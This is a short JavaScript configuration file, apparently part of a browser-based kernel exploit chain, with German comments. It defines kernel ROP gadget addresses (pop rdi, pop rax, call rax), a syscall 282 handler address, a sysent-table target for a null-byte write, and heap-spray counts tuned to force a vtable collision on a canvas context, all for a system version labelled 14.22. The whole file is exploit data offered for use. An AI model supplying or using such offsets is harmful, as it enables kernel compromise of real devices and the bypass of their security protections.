window.KerOffsets = {
    // Kernel & ROP Adressen (14.22)
    POP_RDI_RET: '0xffffffff804c0511',
    POP_RAX_RET: '0xffffffff80008050',
    CALL_RAX_RET: '0xffffffff8004e779',
    SYSCALL_282_HND: '0xffffffff808cebbc',
    
    // Das Ziel für das Null-Byte (Sysent Table)
    TARGET_WRITE: '0xffffffff81093760', 
    
    // Heap Spray Parameter
    SPRAY_COUNT: 300,     // Erhöht von 50, um VTable-Kollision zu erzwingen
    ARRAY_ELEMENTS: 96    // 96 * 8 Bytes = 768 Bytes (Canvas Context Größe)
};
